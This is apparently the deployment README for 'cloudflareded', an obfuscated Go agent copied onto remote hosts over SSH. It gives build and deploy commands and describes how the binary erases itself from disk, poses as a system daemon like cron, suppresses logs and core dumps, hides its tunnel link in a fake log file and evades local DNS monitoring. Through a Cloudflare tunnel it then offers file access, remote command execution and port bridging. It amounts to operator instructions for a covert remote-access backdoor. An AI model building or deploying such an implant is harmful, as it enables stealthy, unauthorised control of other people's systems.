# Cloudflareded, Deploy Notes

## Build (in WSL, from repo root)

```bash
./build.sh          # -> dist/cloudflareded (linux/amd64, static, garble'd, ~25MB)
```

First build needs:
- `go install mvdan.cc/garble@latest` (install with go1.27+: `PATH=$HOME/sdk/go1.27.4/bin:$PATH go install mvdan.cc/garble@latest`)
- a real GOROOT copy of go1.27.4 at `~/sdk/go1.27.4` (garble cannot patch a toolchain inside GOMODCACHE):

```bash
mkdir -p ~/sdk && cp -r ~/go/pkg/mod/golang.org/toolchain@v0.0.1-go1.27.4.linux-amd64 ~/sdk/go1.27.4 && chmod -R u+w ~/sdk/go1.27.4
```

## Deploy to a remote host

```bash
scp dist/cloudflareded user@host:/tmp/cf        # any name/path
ssh user@host '/tmp/cf'                          # no flags, nothing else
# optionally: PASSWORD already baked; CFDED_PASSWORD="pw" /tmp/cf to override
```

- The binary **deletes itself** immediately: it re-execs from a memfd and unlinks the on-disk copy.
- It masquerades as a daemon already present on the host (e.g. `cron`, `atd`, `pipewire`) and silences all output.
- The panel password is **baked into the binary at build time** (`build.sh` prints it; `PASSWORD=... ./build.sh` to choose your own). Nothing password-related is ever written to the host.
- The panel path is fixed (`secparty`); override with `--hub-path <name>`.
- Legacy form, still supported, keeps the panel path in a file instead:

```bash
ssh user@host '/tmp/cf agent --admin-secret-file /tmp/cf.k'
# optionally: CFDED_PASSWORD="YOUR-PASSWORD" /tmp/cf agent ... to choose your own
```

- The binary **deletes itself** immediately: it re-execs from a memfd and unlinks the on-disk copy.
- It **hardens itself**: `RLIMIT_CORE=0`, so a crash cannot write tokens or sessions to
  disk, and its `/proc/<pid>` entries (environ, exe, mem, cwd) are closed to every
  other user, including the same uid.
- Only the login page and its stylesheet are public; panel HTML/JS needs a signed-in
  session, and no served byte carries a tool-specific marker.
- It masquerades as a daemon already present on the host (e.g. `cron`, `atd`, `pipewire`) and silences all output.
- The panel password is **baked into the binary at build time** (`build.sh` prints it; `PASSWORD=... ./build.sh` to choose your own). Nothing password-related is ever written to the host.
- Only the tunnel link lands in a hidden, benign-named file:

```
/tmp/.systemd-networkd.log        # 0600, looks like a leftover service log
```

- After ~10s retrieve it once, then delete it:

```bash
ssh user@host 'cat /tmp/.systemd-networkd.log && rm /tmp/.systemd-networkd.log /tmp/.d.k'
# https://word-word-word.trycloudflare.com/<panel-path>
```

- Open the link, sign in with the build password.

## Reliability

The agent never exits on tunnel loss or provisioning failures: it re-provisions with exponential backoff (2s → 5min) and rewrites the status file with the new link whenever the tunnel URL changes. It only stops if the process is killed. If the host reboots, the agent is gone (in-memory state), redeploy.

## Panel

- **Connections**: add a TCP or HTTP connection (name, target like `127.0.0.1:27017`). The panel generates the client command with a fresh per-connection token:

```
cloudflared access tcp --hostname https://<tunnel>/<panel-path>/tcp/mongo \
  --url 127.0.0.1:28871 --header "X-Session-Id: <token>"
```

The token header name defaults to `X-Session-Id`. Override it with the
hidden agent flag (use the same name in the client's `--header`):

```bash
./cloudflareded agent --admin-secret-file /tmp/.d.k --token-header X-Thing
```

- **Files**: browse/read/write/rename/delete/download.
- **Exec**: run argv commands on the remote host.

## Client usage

Bridge a remote service to a local port with stock cloudflared:

```bash
cloudflared access tcp \
  --hostname "https://<tunnel>/<panel-path>/tcp/mongo" \
  --url 127.0.0.1:28871 \
  --header "X-Session-Id: <token from the panel>"
```

Then point any client at `127.0.0.1:28871` as if the service were local.

## Status file lifecycle

`/tmp/.systemd-networkd.log` exists only while the tunnel is up:

- removed at startup if a previous run left one behind,
- rewritten (0600, link only) whenever the tunnel re-provisions,
- removed when the tunnel drops, when a round ends, and on graceful exit.

If the file is present, the agent is connected. If it is missing, the agent
is retrying. A `SIGKILL` cannot run cleanup, so a hard-killed agent can
leave a stale file; the next start removes it.

## Logging and DNS

- The agent writes no logs to the host. Internally everything goes to
  stderr, which is redirected to `/dev/null` before the tunnel starts;
  crash reporting, metrics and the management channel are compiled out.
- Core dumps are disabled at startup, so a crash cannot write memory to
  disk.
- Provisioning hostnames are resolved over DNS-over-HTTPS, and edge
  discovery tries DNS-over-TLS first, so the host's plaintext resolver
  does not see tunnel-related lookups. Generic traffic to a public
  resolver is all that remains.

## OPSEC notes

- State (connections, tokens, sessions) is memory-only; a reboot clears everything.
- No disk writes except the operator-specified secret file and its `.url` sibling (delete both after reading, as above).
- The tunnel speaks ordinary Cloudflare-edge HTTPS (http2 transport; QUIC is disabled by default for MTU-broken networks).
- `CFDED_DEBUG=1` disables output silencing (only for operator debugging; never set on a deployed host).
